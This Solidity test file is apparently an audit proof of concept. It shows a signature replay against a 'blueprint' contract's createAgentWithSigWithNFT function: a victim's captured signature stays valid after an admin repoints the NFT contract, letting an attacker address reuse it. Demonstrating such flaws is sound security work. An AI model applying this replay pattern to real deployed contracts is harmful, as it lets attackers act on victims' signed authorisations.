// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        _victim(victim);
        _protocol(address(blueprint));

        // 1. Real NFT contract, victim owns tokenId 1
        MockERC721 realNFT = new MockERC721();
        blueprint.setNFTContractAddress(address(realNFT));
        realNFT.mint(victim, 1);

        // 2. Victim signs a deployment request
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // 3. Admin repoints NFT contract to a new one; victim still owns tokenId 1
        MockERC721 newNFT = new MockERC721();
        blueprint.setNFTContractAddress(address(newNFT));
        newNFT.mint(victim, 1);

        // 4. Attacker replays the captured signature
        address attacker = address(0xBEEF);
        _attacker(attacker);
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), url, sig, 1);

        // 5. Signature remains valid across the NFT contract repoint
        assertTrue(requestID != bytes32(0), "replay failed");
    }
}
